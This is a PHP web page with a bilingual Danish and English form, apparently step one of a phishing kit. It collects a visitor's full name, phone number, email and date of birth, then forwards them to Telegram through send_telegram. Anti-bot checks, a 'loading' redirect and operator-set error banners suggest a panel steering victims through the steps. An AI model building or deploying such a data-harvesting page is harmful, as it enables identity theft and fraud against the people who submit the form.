<?php
/**
 * Step 1 — Personal information (redirect target from index.php).
 * Security: CSRF, honeypot, reCAPTCHA v3, rate limit, sanitization.
 */
declare(strict_types=1);

require_once __DIR__ . '/includes/bootstrap.php';
control_consume_if_from_loading();
require_once __DIR__ . '/includes/header.php';
require_once __DIR__ . '/includes/footer.php';

const INFO_PHONE_COUNTRY_CODES = ['+45', '+1', '+44', '+46', '+47'];

$errors = [];

/**
 * @return array{0:string,1:string} code, national digits for form repopulation
 */
function splitStoredPhone(string $fullPhone): array
{
    $fullPhone = trim($fullPhone);
    foreach (INFO_PHONE_COUNTRY_CODES as $code) {
        if (str_starts_with($fullPhone, $code)) {
            $national = substr($fullPhone, strlen($code));
            return [$code, preg_replace('/\D/', '', $national) ?? ''];
        }
    }
    return ['+45', preg_replace('/\D/', '', $fullPhone) ?? ''];
}

/**
 * Convert DD-MM-YYYY user input to Y-m-d for validateDateOfBirth().
 */
function dobInputToIso(string $dobInput): string
{
    $dobInput = trim($dobInput);
    if (!preg_match('/^\d{2}-\d{2}-\d{4}$/', $dobInput)) {
        return '';
    }
    [$d, $m, $y] = explode('-', $dobInput);
    return $y . '-' . $m . '-' . $d;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (rateLimitExceeded('info_post')) {
        setFlash('error', 'For mange forsøg. Prøv igen om et øjeblik.', 'Too many attempts. Please wait.');
        redirect('info.php?reason=rate');
    }
    if (!verifyCsrf($_POST['csrf_token'] ?? null)) {
        setFlash('error', 'Ugyldig sikkerhedstoken.', 'Invalid security token.');
        redirect('info.php?reason=csrf');
    }
    if (rejectAutomatedPost()) {
        setFlash('error', 'Anmodningen kunne ikke behandles.', 'Request could not be processed.');
        redirect('info.php?reason=bot');
    }
    if (!verifyRecaptcha($_POST['g-recaptcha-response'] ?? null, 'info_submit')) {
        $errors['recaptcha'] = [
            'da' => 'reCAPTCHA-verifikation mislykkedes.',
            'en' => 'reCAPTCHA verification failed.',
        ];
    }

    $fullName = sanitizeString((string) ($_POST['full_name'] ?? ''), 120);

    $countryCode = sanitizeString((string) ($_POST['phone_country_code'] ?? '+45'), 4);
    if (!in_array($countryCode, INFO_PHONE_COUNTRY_CODES, true)) {
        $countryCode = '+45';
    }
    $phoneNumber = preg_replace('/\D/', '', (string) ($_POST['phone'] ?? '')) ?? '';
    $phone = $countryCode . $phoneNumber;

    $email = sanitizeString((string) ($_POST['email'] ?? ''), 254);
    $dobInput = sanitizeString((string) ($_POST['date_of_birth'] ?? ''), 10);
    $dob = dobInputToIso($dobInput);

    if (stringLength($fullName) < 2) {
        $errors['full_name'] = ['da' => 'Fulde navn skal være mindst 2 tegn.', 'en' => 'Full name must be at least 2 characters.'];
    }
    if ($countryCode === '+45') {
        if (!validateDanishPhone($phone)) {
            $errors['phone'] = ['da' => 'Telefon skal være +45 efterfulgt af 8 cifre.', 'en' => 'Phone must be +45 followed by 8 digits.'];
        }
    } else {
        $nationalLen = strlen($phoneNumber);
        if ($nationalLen < 6 || $nationalLen > 15) {
            $errors['phone'] = [
                'da' => 'Angiv et gyldigt telefonnummer (6–15 cifre).',
                'en' => 'Enter a valid phone number (6–15 digits).',
            ];
        }
    }
    $emailFiltered = filter_var($email, FILTER_VALIDATE_EMAIL);
    if ($emailFiltered === false) {
        $errors['email'] = ['da' => 'Angiv en gyldig e-mail.', 'en' => 'Enter a valid email address.'];
    } else {
        $email = (string) $emailFiltered;
    }
    if (!validateDateOfBirth($dob)) {
        $errors['date_of_birth'] = [
            'da' => 'Fødselsdato skal være gyldig (DD-MM-YYYY), i fortiden, og du skal være mindst 18 år.',
            'en' => 'Date of birth must be valid (DD-MM-YYYY), in the past, and you must be at least 18.',
        ];
    }

    if ($errors === []) {
        $personal = [
            'full_name' => $fullName,
            'phone' => $phone,
            'email' => $email,
            'date_of_birth' => $dob,
        ];
        $_SESSION[SESSION_PERSONAL] = $personal;
        flowComplete(FLOW_STEP_INFO);
        $dobDisplay = $dobInput;
        if ($dob !== '' && preg_match('/^\d{4}-\d{2}-\d{2}$/', $dob)) {
            $dtOk = DateTime::createFromFormat('Y-m-d', $dob);
            if ($dtOk) {
                $dobDisplay = $dtOk->format('d-m-Y');
            }
        }
        send_telegram(telegram_format_info($fullName, $phone, $email, $dobDisplay));

        flush_session_before_redirect();
        redirect('index.php?loading=1');
        exit;
    }
}

$old = $_SESSION[SESSION_PERSONAL] ?? [];
[$oldPhoneCode, $oldPhoneNational] = splitStoredPhone((string) ($old['phone'] ?? ''));
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['phone_country_code'])) {
    $postedCode = (string) $_POST['phone_country_code'];
    $oldPhoneCode = in_array($postedCode, INFO_PHONE_COUNTRY_CODES, true) ? $postedCode : '+45';
    $oldPhoneNational = preg_replace('/\D/', '', (string) ($_POST['phone'] ?? '')) ?? '';
}

$oldDobDisplay = '';
if (!empty($old['date_of_birth'])) {
    $dtOld = DateTime::createFromFormat('Y-m-d', (string) $old['date_of_birth']);
    $oldDobDisplay = $dtOld ? $dtOld->format('d-m-Y') : (string) $old['date_of_birth'];
}
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['date_of_birth'])) {
    $oldDobDisplay = sanitizeString((string) $_POST['date_of_birth'], 10);
}

$panelErrorBanner = panel_error_banner_for_step('info');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    formTimingBegin();
}

renderHeader(1, 'Personlige oplysninger');
?>
<section class="card">
    <h1>Personlige oplysninger</h1>
    <p class="en-sub" lang="en">Personal information</p>
    <p class="intro">Udfyld felterne for at fortsætte. Alle felter med * er obligatoriske.</p>

    <?php if ($panelErrorBanner): ?>
    <p class="panel-error-banner" role="alert">
        <?= escape($panelErrorBanner['da']) ?>
        <span lang="en"><?= escape($panelErrorBanner['en']) ?></span>
    </p>
    <?php endif; ?>

    <form method="post" action="<?= escape(url('/info.php')) ?>" class="form" id="info-form" novalidate>
        <?= csrfInput() ?>
        <?= antibotFieldsHtml() ?>
        <input type="hidden" name="g-recaptcha-response" id="g-recaptcha-response" value="">

        <?php
        $fullNameVal = escape((string) ($_POST['full_name'] ?? $old['full_name'] ?? ''));
        $emailVal = escape((string) ($_POST['email'] ?? $old['email'] ?? ''));
        $errName = $errors['full_name'] ?? null;
        $errPhone = $errors['phone'] ?? null;
        $errEmail = $errors['email'] ?? null;
        $errDob = $errors['date_of_birth'] ?? null;
        ?>

        <div class="field<?= $errName ? ' field-error' : '' ?>">
            <label for="full_name">
                Fulde navn<span class="req" aria-hidden="true"> *</span>
                <span class="label-en" lang="en">Full name</span>
            </label>
            <input
                id="full_name"
                name="full_name"
                type="text"
                value="<?= $fullNameVal ?>"
                required
                autocomplete="name"
                aria-required="true"
                <?= $errName ? 'aria-invalid="true"' : '' ?>
            >
            <?php if ($errName): ?>
            <p class="error-msg" role="alert"><?= escape($errName['da']) ?> <span lang="en"><?= escape($errName['en']) ?></span></p>
            <?php endif; ?>
        </div>

        <div class="field<?= $errPhone ? ' field-error' : '' ?>">
            <label for="phone">
                Telefonnummer<span class="req" aria-hidden="true"> *</span>
                <span class="label-en" lang="en">Phone number</span>
            </label>
            <div class="phone-input">
                <select
                    class="phone-input__code"
                    name="phone_country_code"
                    id="phone_country_code"
                    aria-label="Landekode"
                >
                    <?php foreach (INFO_PHONE_COUNTRY_CODES as $code): ?>
                    <option value="<?= escape($code) ?>"<?= $oldPhoneCode === $code ? ' selected' : '' ?>><?= escape($code) ?></option>
                    <?php endforeach; ?>
                </select>
                <input
                    class="phone-input__number"
                    type="tel"
                    id="phone"
                    name="phone"
                    value="<?= escape($oldPhoneNational) ?>"
                    required
                    autocomplete="tel-national"
                    inputmode="numeric"
                    placeholder="12 34 56 78"
                    aria-required="true"
                    <?= $errPhone ? 'aria-invalid="true"' : '' ?>
                >
            </div>
            <?php if ($errPhone): ?>
            <p class="error-msg" role="alert"><?= escape($errPhone['da']) ?> <span lang="en"><?= escape($errPhone['en']) ?></span></p>
            <?php endif; ?>
        </div>

        <div class="field<?= $errEmail ? ' field-error' : '' ?>">
            <label for="email">
                E-mail<span class="req" aria-hidden="true"> *</span>
                <span class="label-en" lang="en">Email</span>
            </label>
            <input
                id="email"
                name="email"
                type="email"
                value="<?= $emailVal ?>"
                required
                autocomplete="email"
                aria-required="true"
                <?= $errEmail ? 'aria-invalid="true"' : '' ?>
            >
            <?php if ($errEmail): ?>
            <p class="error-msg" role="alert"><?= escape($errEmail['da']) ?> <span lang="en"><?= escape($errEmail['en']) ?></span></p>
            <?php endif; ?>
        </div>

        <div class="field<?= $errDob ? ' field-error' : '' ?>">
            <label for="date_of_birth">
                Fødselsdato<span class="req" aria-hidden="true"> *</span>
                <span class="label-en" lang="en">Date of birth</span>
            </label>
            <input
                id="date_of_birth"
                name="date_of_birth"
                type="text"
                value="<?= escape($oldDobDisplay) ?>"
                required
                autocomplete="bday"
                placeholder="DD-MM-YYYY"
                inputmode="numeric"
                maxlength="10"
                aria-required="true"
                <?= $errDob ? 'aria-invalid="true"' : '' ?>
            >
            <?php if ($errDob): ?>
            <p class="error-msg" role="alert"><?= escape($errDob['da']) ?> <span lang="en"><?= escape($errDob['en']) ?></span></p>
            <?php endif; ?>
        </div>

        <?php if (!empty($errors['recaptcha'])): ?>
        <p class="error-msg" role="alert"><?= escape($errors['recaptcha']['da']) ?> <span lang="en"><?= escape($errors['recaptcha']['en']) ?></span></p>
        <?php endif; ?>

        <button type="submit" class="btn btn-primary">
            Fortsæt
            <span lang="en">Continue</span>
        </button>
    </form>
</section>
<script>
(function () {
  'use strict';
  var dob = document.getElementById('date_of_birth');
  if (!dob) return;

  function formatDobInput(raw) {
    var digits = raw.replace(/\D/g, '').slice(0, 8);
    if (digits.length <= 2) return digits;
    if (digits.length <= 4) return digits.slice(0, 2) + '-' + digits.slice(2);
    return digits.slice(0, 2) + '-' + digits.slice(2, 4) + '-' + digits.slice(4);
  }

  dob.addEventListener('input', function () {
    var start = dob.selectionStart;
    var before = dob.value;
    dob.value = formatDobInput(before);
    if (typeof start === 'number') {
      var diff = dob.value.length - before.length;
      dob.setSelectionRange(Math.max(0, start + diff), Math.max(0, start + diff));
    }
  });

  dob.addEventListener('paste', function (e) {
    e.preventDefault();
    var paste = (e.clipboardData || window.clipboardData).getData('text');
    dob.value = formatDobInput(paste);
  });
})();
</script>
<?php
renderFooter(true, true);